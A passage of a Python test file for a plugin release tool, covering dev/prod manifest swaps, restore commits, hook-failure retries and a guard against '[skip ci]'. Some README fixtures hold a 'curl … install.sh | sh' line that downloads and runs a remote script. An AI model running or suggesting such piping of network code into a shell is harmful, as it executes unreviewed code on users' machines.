    _git(["commit", "-m", "feat: unrelated PR 1"], cwd=d)

    (root / "unrelated2.txt").write_text("pr 2\n")
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "feat: unrelated PR 2"], cwd=d)

    # Copy the real restore-dev-plugin.sh into the test repo
    _install_restore_script(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add restore script"], cwd=d)

    # Capture HEAD before running the script so the "no commit" contract
    # can be asserted against a concrete baseline rather than by absence.
    head_before = subprocess.run(
        ["git", "rev-parse", "HEAD"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()

    # Run the script
    subprocess.run(
        ["bash", str(root / "scripts" / "restore-dev-plugin.sh")],
        cwd=d,
        check=True,
        capture_output=True,
    )

    # Verify plugin.json now has the dev name
    restored = json.loads((plugin_dir / "plugin.json").read_text())
    assert restored["name"] == "test-dev"

    # Restore the newest commands, not the snapshot from the last manifest edit.
    assert (commands_dir / "hello.md").read_text() == "# Hello\nUpdated command\n"
    assert (commands_dir / "hello-dev.md").read_text() == (
        "# Hello dev\nLatest dev command\n"
    )

    # Contract: the script stages but does NOT commit — HEAD is unchanged
    # and the restored files are in the index, waiting for the caller
    # (Phase 9) to re-stamp the version and commit once.
    head_after = subprocess.run(
        ["git", "rev-parse", "HEAD"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()
    assert head_after == head_before, "restore-dev-plugin.sh must not commit"

    staged = subprocess.run(
        ["git", "diff", "--cached", "--name-only"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.split()
    expected = (plugin_dir / "plugin.json").relative_to(root).as_posix()
    assert expected in staged
    assert (commands_dir / "hello-dev.md").relative_to(root).as_posix() in staged


def test_restore_dev_plugin_errors_when_no_dev_commit(tmp_path: Path) -> None:
    """restore-dev-plugin.sh exits non-zero when no dev commit exists."""
    root = tmp_path / "repo"
    root.mkdir()
    _init_git_repo(root)
    d = str(root)

    # Create plugin state that never had -dev in the name
    plugin_dir = root / ".claude-plugin"
    plugin_dir.mkdir()
    (plugin_dir / "plugin.json").write_text(
        json.dumps({"name": "test", "version": "0.1.0"}, indent=2) + "\n"
    )
    commands_dir = root / "commands"
    commands_dir.mkdir()
    (commands_dir / "hello.md").write_text("# Hello\n")
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add plugin without dev name"], cwd=d)

    # Copy the real restore-dev-plugin.sh
    _install_restore_script(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add restore script"], cwd=d)

    # Run the script — should fail
    result = subprocess.run(
        ["bash", str(root / "scripts" / "restore-dev-plugin.sh")],
        cwd=d,
        capture_output=True,
        text=True,
    )
    assert result.returncode != 0
    assert "No commit found with dev plugin name" in result.stderr


@pytest.mark.parametrize("subdir", [False, True])
@pytest.mark.parametrize("crlf_bom", [False, True])
def test_phase9_dev_restore_single_commit_with_restamp(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, *, subdir: bool, crlf_bom: bool
) -> None:
    """Phase 9 lands the dev restore and version re-stamp in one commit.

    The previous shape ran restore-dev-plugin.sh (which committed on its
    own with --no-verify), noticed the version had been reverted along
    with the name, and then --amend --no-edit --no-verify'd to correct
    it. Both --no-verify uses are banned. The new shape has the script
    stage but not commit; this phase re-stamps and commits once with
    hooks running. The observable evidence of the new shape is: HEAD is
    a single new commit (not an amend of one, not a commit-plus-amend
    pair), and it carries both the name flip and the correct version.
    """

    root = _make_release_project(tmp_path, subdir=subdir)
    d = str(root)
    plugin_root = root / "plugin" if subdir else root

    # Establish a dev-state commit that also carries a -dev command
    # file, so restore-dev-plugin.sh's `git checkout ... commands/` has
    # something to walk back to.
    plugin_json = plugin_root / ".claude-plugin" / "plugin.json"
    commands_dir = plugin_root / "commands"
    commands_dir.mkdir(parents=True, exist_ok=True)
    (commands_dir / "hello-dev.md").write_text("# hello-dev\n")
    # Include manifest metadata so this fixture exercises restoring both
    # the manifest and commands before the caller re-stamps the version.
    plugin_json.write_text(
        json.dumps(
            {"name": "test-dev", "version": "0.1.0", "description": "d"},
            indent=2,
        )
        + "\n"
    )
    if crlf_bom:
        dev_text = plugin_json.read_text().replace("\n", "\r\n")
        plugin_json.write_bytes(("\ufeff" + dev_text).encode())
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add dev command"], cwd=d)

    # Simulate the release-branch merge: on main plugin.json is already in
    # prod state at the just-released version and the -dev command has
    # been removed. The dev-named commit that restore-dev-plugin.sh
    # walks back to still has the previous version and the dev command.
    plugin_json.write_text(
        json.dumps({"name": "test", "version": "0.2.0"}, indent=2) + "\n"
    )
    (commands_dir / "hello-dev.md").unlink()
    _git(["add", "-A"], cwd=d)
    _git(["commit", "-m", "chore: release v0.2.0 (post-merge)"], cwd=d)

    # Swap in the real restore script (the fake in _make_release_project
    # only does `git commit --allow-empty`, which does not exercise the
    # stage-only contract this test is asserting).
    scripts_dir = root / "scripts"
    real_script = _Path(__file__).parent.parent / "scripts" / "restore-dev-plugin.sh"
    (scripts_dir / "restore-dev-plugin.sh").write_text(real_script.read_text())
    (scripts_dir / "restore-dev-plugin.sh").chmod(0o755)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "install real restore script"], cwd=d)

    # README pointing at the project so the SHA bump has something to
    # rewrite — this exercises the second Phase 9 commit as well and
    # lets us assert the exact commit sequence.
    (root / "README.md").write_text(
        "# proj\n\n```bash\n"
        "curl -fsSL https://raw.githubusercontent.com/"
        "punt-labs/proj/abc1234/install.sh | sh\n"
        "```\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "sha-pinned readme"], cwd=d)

    base_head = subprocess.run(
        ["git", "rev-parse", "HEAD"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()

    def fake_pr_merge(
        *,
        cwd: Path,
        branch: str,
        title: str,
        body: str = "",
        dry_run: bool = False,
    ) -> str:
        return "abc1234"

    monkeypatch.setattr(release, "_pr_merge", fake_pr_merge)

    info = detect(root)
    _phase9_post_release(info, "0.2.0", dry_run=False)

    # Post-release branch has the restore commit and the README-SHA
    # commit — exactly two commits ahead of the base. The restore
    # commit is a single new commit, not a commit-plus-amend pair, so
    # the count is the primary evidence that the amend is gone.
    log = (
        subprocess.run(
            ["git", "log", "--format=%s", f"{base_head}..HEAD"],
            cwd=d,
            capture_output=True,
            text=True,
            check=True,
        )
        .stdout.strip()
        .splitlines()
    )
    assert log == [
        "chore: restore dev plugin state",
    ], log

    # The restore commit — HEAD — must contain both the plugin.json
    # revert and the version re-stamp. If the script had committed
    # first, the re-stamp would either be in HEAD (a second commit) or
    # would have required the --amend path this refactor deleted.
    restore_files = _commit_files(root, ref="HEAD")
    assert plugin_json.relative_to(root).as_posix() in restore_files

    raw = plugin_json.read_bytes().decode()
    restored = json.loads(raw.removeprefix("\ufeff"))
    assert restored["name"] == "test-dev"
    assert restored["version"] == "0.2.0"
    if crlf_bom:
        assert raw.startswith("\ufeff")
        assert "\n" not in raw.replace("\r\n", "")


def test_phase09_post_release_commit_never_marks_skip_ci() -> None:
    """The dev-restore commit message must not carry [skip ci].

    GitHub Actions honors [skip ci] on ``pull_request`` triggers, so a
    marked commit skips the branch-protected lint/test/docs workflows —
    and the PR becomes unmergeable because the required checks never
    ran. Guard against reintroduction by scanning the phase 9 module.
    """
    phase9 = (
        _Path(__file__).parent.parent
        / "src"
        / "punt_kit"
        / "phases"
        / "phase09_post_release.py"
    )
    text = phase9.read_text(encoding="utf-8")
    # Strip full-line comments so the explanatory comment about the
    # marker does not trigger the scan.
    code_lines = [
        line for line in text.splitlines() if not line.lstrip().startswith("#")
    ]
    code = "\n".join(code_lines)
    assert "[skip ci]" not in code, (
        "phase 9 post-release commit message must not carry [skip ci] — "
        "branch protection requires lint/test/docs to run on the PR."
    )


def test_phase4_release_pr_swap_script_failure_retries_cleanly(
    tmp_path: Path,
) -> None:
    """A rejected plugin-swap commit (a real pre-commit hook, exactly the
    failure mode the module docstring documents) must diagnose, and a
    clean retry from the same starting state must still land a
    production-shaped commit and reach merge.

    Uses the *real* release-plugin.sh with a real rejecting pre-commit
    hook — not fault injection at the `ops.run` boundary — so the first
    attempt genuinely leaves the tree mutated and staged but uncommitted
    (the partial state this phase's HEAD-consult retry exists to recover
    from), and the second attempt proves the retry produces the actual
    production-shaped result: name swapped, dev command removed, merge
    reached. A fault-injection test would intercept the whole script call
    and never reach that partial state at all. `bash
    scripts/release-plugin.sh` must not default to check=True: a rejected
    commit would leak a raw CalledProcessError instead of a diagnosed
    message.
    """

    root = _make_release_project(tmp_path)
    d = str(root)

    # Install the real release-plugin.sh — the _make_release_project fake
    # is `git commit --allow-empty` and would not exercise the
    # tree-mutation-and-stage path a real hook rejection leaves behind.
    real_script = _Path(__file__).parent.parent / "scripts" / "release-plugin.sh"
    release_script = root / "scripts" / "release-plugin.sh"
    release_script.write_text(real_script.read_text())
    release_script.chmod(0o755)

    # release-plugin.sh removes commands/*-dev.md as part of the swap; the
    # fixture ships no commands/ directory, so add one -dev command so the
    # script has something to `git rm`.
    commands_dir = root / "commands"
    commands_dir.mkdir(parents=True, exist_ok=True)
    (commands_dir / "hello-dev.md").write_text("# hello-dev\n")
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "install real release script"], cwd=d)

    info = detect(root)
    pre_head = _git_out(["rev-parse", "HEAD"], cwd=d)

    hooks_dir = root / ".git" / "hooks"
    pre_commit_hook = hooks_dir / "pre-commit"
    pre_commit_hook.write_text("#!/bin/sh\nexit 1\n")
    pre_commit_hook.chmod(0o755)

    ops = _fault_ops(passthrough=[["bash", str(release_script)]])

    def _unreachable_merge(**_kwargs: object) -> str:
        raise AssertionError("merge must not run when the swap script fails")

    def _unreachable_pin(*_args: object, **_kwargs: object) -> None:
        raise AssertionError("readme pin must not run when the swap script fails")

    with pytest.raises(ReleaseError, match=re.escape(str(release_script))):
        Phase4ReleasePr(info, "0.2.0", dry_run=False, ops=ops).run(
            merge=_unreachable_merge, land_readme_sha_pin=_unreachable_pin
        )

    # The rejected commit leaves HEAD unchanged but the plugin swap staged.
    assert _git_out(["rev-parse", "HEAD"], cwd=d) == pre_head
    staged_pj = json.loads(_git_out(["show", ":.claude-plugin/plugin.json"], cwd=d))
    assert staged_pj["name"] == "test"
    assert "hello-dev.md" in _git_out(["status", "--porcelain"], cwd=d)

    pre_commit_hook.unlink()

    merged: dict[str, object] = {}

    def _capture_merge(**kwargs: object) -> str:
        merged.update(kwargs)
        return "abc1234"

    def _capture_pin(*_args: object, **_kwargs: object) -> None:
        return None

    resumed_ops = _fault_ops(passthrough=[["bash", str(release_script)]])
    Phase4ReleasePr(info, "0.2.0", dry_run=False, ops=resumed_ops).run(
        merge=_capture_merge, land_readme_sha_pin=_capture_pin
    )

    assert _git_out(["rev-parse", "HEAD"], cwd=d) != pre_head
    head_pj = json.loads(_git_out(["show", "HEAD:.claude-plugin/plugin.json"], cwd=d))
    assert head_pj["name"] == "test"
    assert not (commands_dir / "hello-dev.md").exists()
    assert merged.get("branch") == "release/v0.2.0"


@pytest.mark.parametrize("subdir", [False, True])
def test_phase4_resumes_when_prior_swap_staged_but_uncommitted(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, *, subdir: bool
) -> None:
    """Resume a staged but uncommitted plugin swap by consulting HEAD.

    Phase 4 must commit the swap before merging, or the release tag could
    still carry the dev plugin name. Check both manifest layouts.
    """

    root = _make_release_project(tmp_path, subdir=subdir)
    d = str(root)
    plugin_root = root / "plugin" if subdir else root
    pj_rel = (plugin_root / ".claude-plugin" / "plugin.json").relative_to(root)
    pj_spec = pj_rel.as_posix()
    commands_rel = (plugin_root / "commands").relative_to(root).as_posix()

    # Install the real release-plugin.sh — the _make_release_project
    # fake is `git commit --allow-empty` and would not exercise the
    # tree-mutation-and-stage path this test asserts against.
    real_script = _Path(__file__).parent.parent / "scripts" / "release-plugin.sh"
    (root / "scripts" / "release-plugin.sh").write_text(real_script.read_text())
    (root / "scripts" / "release-plugin.sh").chmod(0o755)

    # release-plugin.sh removes commands/*-dev.md as part of the swap;
    # the fixture ships no commands/ directory, so add one -dev command
    # so the script has something to `git rm`.
    commands_dir = plugin_root / "commands"
    commands_dir.mkdir(parents=True, exist_ok=True)
    (commands_dir / "hello-dev.md").write_text("# hello-dev\n")

    # Switch to the release branch phase 2 would have created and
    # commit the fixture into that branch's HEAD. HEAD's plugin.json
    # name is dev at this point — the correct starting state for the
    # phase 4 swap.
    _git(["checkout", "-b", "release/v0.2.0"], cwd=d)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "chore: bump versions to 0.2.0"], cwd=d)

    pre_phase_head = subprocess.run(
        ["git", "rev-parse", "HEAD"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()

    # Simulate the failed-hook state: release-plugin.sh mutated the
    # working tree and staged, but the commit did not land. Do exactly
    # what the script does short of the commit itself.
    plugin_json = root / pj_rel
    prod_pj = json.loads(plugin_json.read_text())
    prod_pj["name"] = "test"
    plugin_json.write_text(json.dumps(prod_pj, indent=2) + "\n")
    _git(["rm", f"{commands_rel}/hello-dev.md"], cwd=d)
    _git(["add", pj_spec], cwd=d)

    # Confirm the setup matches the defect scenario: disk reports prod
    # but HEAD still carries dev.
    assert json.loads(plugin_json.read_text())["name"] == "test"
    head_pj = subprocess.run(
        ["git", "show", f"HEAD:{pj_spec}"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout
    assert json.loads(head_pj)["name"] == "test-dev"

    # Capture what _pr_merge sees. If the swap was skipped, the SHA
    # captured here equals pre_phase_head — the release branch that
    # would be pushed does not contain the swap.
    captured: dict[str, str] = {}

    def fake_pr_merge(
        *,
        cwd: Path,
        branch: str,
        title: str,
        body: str = "",
        dry_run: bool = False,
    ) -> str:
        captured["head_at_push"] = subprocess.run(
            ["git", "rev-parse", "HEAD"],
            cwd=str(cwd),
            capture_output=True,
            text=True,
            check=True,
        ).stdout.strip()
        captured["head_name_at_push"] = json.loads(
            subprocess.run(
                ["git", "show", f"HEAD:{pj_spec}"],
                cwd=str(cwd),
                capture_output=True,
                text=True,
                check=True,
            ).stdout
        )["name"]
        return "abc1234"

    monkeypatch.setattr(release, "_pr_merge", fake_pr_merge)

    # The README pin step runs against a real remote in production; this
    # test has none. Stub it out — the assertions here are about the
    # swap behavior, not the pin.
    def _skip_pin(*_a: object, **_k: object) -> None:
        return None

    monkeypatch.setattr(release, "_land_readme_sha_pin", _skip_pin)

    info = detect(root)
    _phase4_release_pr(info, "0.2.0", dry_run=False)

    assert captured["head_at_push"] != pre_phase_head, (
        "phase 4 skipped the swap and pushed an unchanged branch — the "
        "release tag would land on a commit still carrying the -dev name"
    )
    assert captured["head_name_at_push"] == "test"


@pytest.mark.parametrize(
    ("main_name", "main_version", "refused"),
    [
        pytest.param("test", "0.1.0", True, id="last-release-never-restored"),
        pytest.param("test-dev", "0.1.0", False, id="resume-main-still-dev"),
        pytest.param("test", "0.2.0", False, id="resume-after-this-release-merged"),
    ],
)
def test_phase4_resume_checks_where_the_prod_name_came_from(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    *,
    main_name: str,
    main_version: str,
    refused: bool,
) -> None:
    """An already-swapped HEAD is this release's swap only if main allows it."""
    root = _make_release_project(tmp_path)
    d = str(root)
    plugin_json = root / ".claude-plugin" / "plugin.json"
    plugin_json.write_text(
        json.dumps({"name": main_name, "version": main_version}, indent=2) + "\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "--allow-empty", "-m", "main state"], cwd=d)
    _git(["push", "origin", "HEAD"], cwd=d)
    _git(["fetch", "origin"], cwd=d)
    _git(["checkout", "-b", "release/v0.2.0"], cwd=d)
    plugin_json.write_text(
        json.dumps({"name": "test", "version": "0.2.0"}, indent=2) + "\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "--allow-empty", "-m", "release branch, already swapped"], cwd=d)
    merged: list[str] = []

    def fake_pr_merge(*, cwd: Path, branch: str, **_kwargs: object) -> str:
        merged.append(branch)
        return "abc1234"

    monkeypatch.setattr(release, "_pr_merge", fake_pr_merge)

    def skip_pin(*_args: object, **_kwargs: object) -> None:
        return None

    monkeypatch.setattr(release, "_land_readme_sha_pin", skip_pin)
    info = detect(root)

    if refused:
        with pytest.raises(ReleaseError, match="restore never landed"):
            _phase4_release_pr(info, "0.2.0", dry_run=False)
        assert merged == []
    else:
        _phase4_release_pr(info, "0.2.0", dry_run=False)
        assert merged == ["release/v0.2.0"]


def _resume_phase4_on(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    *,
    main_manifest: dict[str, object],
    commands: dict[str, str],
    fetch: bool,
) -> list[str]:
    """Run a resumed phase 4 against ``main_manifest`` and ``commands`` on main."""
    root = _make_release_project(tmp_path)
    d = str(root)
    (root / ".claude-plugin" / "plugin.json").write_text(
        json.dumps(main_manifest, indent=2) + "\n"
    )
    for name, text in commands.items():
        (root / "commands").mkdir(exist_ok=True)
        (root / "commands" / name).write_text(text)
    _git(["add", "."], cwd=d)
    _git(["commit", "--allow-empty", "-m", "main state"], cwd=d)
    if fetch:
        _git(["fetch", "origin"], cwd=d)
    _git(["checkout", "-b", "release/v0.2.0"], cwd=d)
    (root / ".claude-plugin" / "plugin.json").write_text(
        json.dumps({"name": "test", "version": "0.2.0"}, indent=2) + "\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "--allow-empty", "-m", "release branch, already swapped"], cwd=d)
    merged: list[str] = []

    def fake_pr_merge(*, cwd: Path, branch: str, **_kwargs: object) -> str:
        merged.append(branch)
        return "abc1234"

    def skip_pin(*_args: object, **_kwargs: object) -> None:
        return None

    monkeypatch.setattr(release, "_pr_merge", fake_pr_merge)
    monkeypatch.setattr(release, "_land_readme_sha_pin", skip_pin)
    _phase4_release_pr(detect(root), "0.2.0", dry_run=False)
    return merged


def test_phase4_resume_fetches_main_before_judging_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A stale origin/main that still shows the dev state must not pass."""
    with pytest.raises(ReleaseError, match="restore never landed"):
        _resume_phase4_on(
            tmp_path,
            monkeypatch,
            main_manifest={"name": "test", "version": "0.1.0"},
            commands={},
            fetch=False,
        )


def test_phase4_resume_refuses_a_main_restored_by_name_only(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The dev name without every -dev command is only half a restore."""
    with pytest.raises(ReleaseError, match=r"lacking commands/audit-dev\.md"):
        _resume_phase4_on(
            tmp_path,
            monkeypatch,
            main_manifest={"name": "test-dev", "version": "0.1.0"},
            commands={"audit.md": "a", "init.md": "i", "init-dev.md": "d"},
            fetch=True,
        )


def test_phase4_resume_accepts_a_name_only_plugin(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A plugin with no -dev commands (lux, vox) swaps its name only."""
    merged = _resume_phase4_on(
        tmp_path,
        monkeypatch,
        main_manifest={"name": "test-dev", "version": "0.1.0"},
        commands={"ping.md": "p", "scene.show.md": "s"},
        fetch=True,
    )
    assert merged == ["release/v0.2.0"]


def test_phase9_post_release_restore_commit_failure_retries_cleanly(
    tmp_path: Path,
) -> None:
    """A rejected restore commit must diagnose, and a clean retry from the
    same starting state must still land the restore and reach merge.

    The restore script only stages (never commits — see restore-dev-
    plugin.sh's CONTRACT); Phase 9's own explicit `git commit` is where a
    hook rejection actually lands. That call must not default to
    check=True: the failure would leak a raw CalledProcessError instead of
    the diagnosed message this phase's HEAD-consult idempotency check
    exists to recover from.
    """

    root = _make_release_project(tmp_path)
    d = str(root)

    # Same dev-history scaffold the resume test below builds: a prior dev
    # commit for restore-dev-plugin.sh to walk back to, then the
    # release-branch merge landing prod on main.
    plugin_json = root / ".claude-plugin" / "plugin.json"
    commands_dir = root / "commands"
    commands_dir.mkdir(exist_ok=True)
    (commands_dir / "hello-dev.md").write_text("# hello-dev\n")
    plugin_json.write_text(
        json.dumps(
            {"name": "test-dev", "version": "0.1.0", "description": "d"},
            indent=2,
        )
        + "\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add dev command"], cwd=d)

    plugin_json.write_text(
        json.dumps({"name": "test", "version": "0.2.0"}, indent=2) + "\n"
    )
    (commands_dir / "hello-dev.md").unlink()
    _git(["add", "-A"], cwd=d)
    _git(["commit", "-m", "chore: release v0.2.0 (post-merge)"], cwd=d)

    real_script = _Path(__file__).parent.parent / "scripts" / "restore-dev-plugin.sh"
    (root / "scripts" / "restore-dev-plugin.sh").write_text(real_script.read_text())
    (root / "scripts" / "restore-dev-plugin.sh").chmod(0o755)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "install real restore script"], cwd=d)

    (root / "README.md").write_text(
        "# proj\n\n```bash\n"
        "curl -fsSL https://raw.githubusercontent.com/"
        "punt-labs/proj/abc1234/install.sh | sh\n"
        "```\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add readme"], cwd=d)

    info = detect(root)
    pre_head = _git_out(["rev-parse", "HEAD"], cwd=d)
    restore_script = root / "scripts" / "restore-dev-plugin.sh"

    failing_ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "commit", "-m", "chore: restore dev plugin state"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="pre-commit hook rejected"
                ),
            )
        ],
        passthrough=[["bash", str(restore_script)]],
    )

    def _unreachable_merge(**_kwargs: object) -> str:
        raise AssertionError("merge must not run when the restore commit fails")

    with pytest.raises(ReleaseError, match="restore dev plugin state"):
        Phase9PostRelease(info, "0.2.0", dry_run=False, ops=failing_ops).run(
            merge=_unreachable_merge
        )

    # The restore script legitimately staged its revert (that IS its
    # contract) — only the follow-up commit failed. HEAD must be
    # unchanged; the staged, uncommitted dev-shaped plugin.json is exactly
    # the partial state the HEAD-consult check exists to recover from.
    assert _git_out(["rev-parse", "HEAD"], cwd=d) == pre_head

    merged: dict[str, object] = {}

    def _capture_merge(**kwargs: object) -> str:
        merged.update(kwargs)
        return "abc1234"

    resumed_ops = _fault_ops(passthrough=[["bash", str(restore_script)]])
    Phase9PostRelease(info, "0.2.0", dry_run=False, ops=resumed_ops).run(
        merge=_capture_merge
    )

    assert _git_out(["rev-parse", "HEAD"], cwd=d) != pre_head
    assert merged.get("branch") == "post-release/v0.2.0"


def test_phase9_post_release_restore_script_itself_failing_diagnoses(
    tmp_path: Path,
) -> None:
    """A failing `bash scripts/restore-dev-plugin.sh` itself — distinct
    from the follow-up commit failing, already covered above — must
    diagnose too — it is a separate branch of the same call site."""

    root = _make_release_project(tmp_path)
    info = detect(root)
    restore_script = root / "scripts" / "restore-dev-plugin.sh"

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["bash", str(restore_script)],
                response=CompletedProcessSpec(
                    returncode=1,
                    stderr="ERROR: No commit found with dev plugin name",
                ),
            )
        ]
    )

    def _unreachable_merge(**_kwargs: object) -> str:
        raise AssertionError("merge must not run — restore script fails first")

    with pytest.raises(ReleaseError, match=re.escape(str(restore_script))):
        Phase9PostRelease(info, "0.2.0", dry_run=False, ops=ops).run(
            merge=_unreachable_merge
        )


def test_phase9_post_release_cleanup_diagnoses_checkout_failure(
    tmp_path: Path,
) -> None:
    """A failing `git checkout main` in the no-changes-needed cleanup path
    must diagnose, not leak a raw CalledProcessError."""

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo(root)
    (root / "pyproject.toml").write_text(
        '[project]\nname = "test-pkg"\nversion = "0.1.0"\n'
    )
    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "scaffold"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)
    assert not info.is_plugin

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "checkout", "main"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="error: pre-checkout hook rejected"
                ),
            )
        ]
    )

    def _unreachable_merge(**_kwargs: object) -> str:
        raise AssertionError("merge must not run — cleanup checkout fails first")

    with pytest.raises(ReleaseError, match="git checkout main failed"):
        Phase9PostRelease(info, "0.2.0", dry_run=False, ops=ops).run(
            merge=_unreachable_merge
        )


def test_phase9_post_release_cleanup_diagnoses_branch_delete_failure(
    tmp_path: Path,
) -> None:
    """A failing `git branch -D` in the no-changes-needed cleanup path must
    diagnose, not leak a raw CalledProcessError."""

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo(root)
    (root / "pyproject.toml").write_text(
        '[project]\nname = "test-pkg"\nversion = "0.1.0"\n'
    )
    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "scaffold"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "branch", "-D", "post-release/v0.2.0"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="error: branch is checked out"
                ),
            )
        ]
    )

    def _unreachable_merge(**_kwargs: object) -> str:
        raise AssertionError("merge must not run — cleanup branch delete fails first")

    with pytest.raises(ReleaseError, match="git branch -D post-release/v0.2.0 failed"):
        Phase9PostRelease(info, "0.2.0", dry_run=False, ops=ops).run(
            merge=_unreachable_merge
        )


def test_phase9_resumes_when_prior_restore_staged_but_uncommitted(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Resume a staged but uncommitted dev restore by consulting HEAD.

    Phase 9 must commit the restore separately, or the README pin commit
    would sweep the staged manifest into its own changes.
    """

    root = _make_release_project(tmp_path)
    d = str(root)

    # Build the same dev-history scaffold the single-commit test uses:
    # a prior dev commit for restore-dev-plugin.sh to walk back to,
    # then the release-branch merge landing prod on main.
    plugin_json = root / ".claude-plugin" / "plugin.json"
    commands_dir = root / "commands"
    commands_dir.mkdir(exist_ok=True)
    (commands_dir / "hello-dev.md").write_text("# hello-dev\n")
    plugin_json.write_text(
        json.dumps(
            {"name": "test-dev", "version": "0.1.0", "description": "d"},
            indent=2,
        )
        + "\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add dev command"], cwd=d)

    plugin_json.write_text(
        json.dumps({"name": "test", "version": "0.2.0"}, indent=2) + "\n"
    )
    (commands_dir / "hello-dev.md").unlink()
    _git(["add", "-A"], cwd=d)
    _git(["commit", "-m", "chore: release v0.2.0 (post-merge)"], cwd=d)

    real_script = _Path(__file__).parent.parent / "scripts" / "restore-dev-plugin.sh"
    (root / "scripts" / "restore-dev-plugin.sh").write_text(real_script.read_text())
    (root / "scripts" / "restore-dev-plugin.sh").chmod(0o755)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "install real restore script"], cwd=d)

    (root / "README.md").write_text(
        "# proj\n\n```bash\n"
        "curl -fsSL https://raw.githubusercontent.com/"
        "punt-labs/proj/abc1234/install.sh | sh\n"
        "```\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "sha-pinned readme"], cwd=d)

    # Enter phase 9 as if a prior run had staged the restore and the
    # commit hook failed. Create the post-release branch by hand (phase
    # 9 will find it and reuse it), then run the script (which stages
    # plugin.json into the dev shape) without following it with a
    # commit.
    _git(["checkout", "-b", "post-release/v0.2.0"], cwd=d)
    subprocess.run(
        ["bash", str(root / "scripts" / "restore-dev-plugin.sh")],
        cwd=d,
        check=True,
        capture_output=True,
    )
    assert json.loads(plugin_json.read_text())["name"] == "test-dev"
    head_pj = subprocess.run(
        ["git", "show", "HEAD:.claude-plugin/plugin.json"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout
    assert json.loads(head_pj)["name"] == "test"
    # Return to main so phase 9's branch-management code re-enters
    # post-release/v0.2.0 through its own path, matching the real
    # resume shape.
    _git(["checkout", "main"], cwd=d)

    base_head = subprocess.run(
        ["git", "rev-parse", "HEAD"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()

    def fake_pr_merge(
        *,
        cwd: Path,
        branch: str,
        title: str,
        body: str = "",
        dry_run: bool = False,
    ) -> str:
        return "abc1234"

    monkeypatch.setattr(release, "_pr_merge", fake_pr_merge)

    info = detect(root)
    _phase9_post_release(info, "0.2.0", dry_run=False)

    log = (
        subprocess.run(
            ["git", "log", "--format=%s", f"{base_head}..HEAD"],
            cwd=d,
            capture_output=True,
            text=True,
            check=True,
        )
        .stdout.strip()
        .splitlines()
    )
    # One commit — dev restore only. Phase 9 leaves README to phase 4. The
    # restore commit must land cleanly regardless of the prior mid-hook stage.
    assert log == [
        "chore: restore dev plugin state",
    ], log

    # The restore commit — HEAD — must carry plugin.json. A skipped
    # restore would leave a stray staged plugin.json rather than a
    # proper commit.
    restore_files = _commit_files(root, ref="HEAD")
    assert ".claude-plugin/plugin.json" in restore_files

    restored = json.loads(plugin_json.read_text())
    assert restored["name"] == "test-dev"
    assert restored["version"] == "0.2.0"


# --- Phase 10 concurrent propagation ---


def test_phase10_propagate_runs_concurrently(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """All three propagation functions are called even when running concurrently."""
    root = _make_release_project(tmp_path)
    info = detect(root)

    calls: list[str] = []
    barrier = threading.Barrier(3, timeout=5)

    def mock_install_all(*args: object, **kwargs: object) -> None:
        calls.append("install_all")
        barrier.wait()

    def mock_marketplace(*args: object, **kwargs: object) -> None:
        calls.append("marketplace")
        barrier.wait()

    def mock_website(*args: object, **kwargs: object) -> None:
        calls.append("website")
        barrier.wait()

    monkeypatch.setattr(release, "_propagate_install_all", mock_install_all)
    monkeypatch.setattr(release, "_propagate_marketplace", mock_marketplace)
    monkeypatch.setattr(release, "_propagate_website", mock_website)

    def _noop_reset(*args: object, **kwargs: object) -> None:
        pass

    monkeypatch.setattr(release, "_reset_propagation_siblings", _noop_reset)

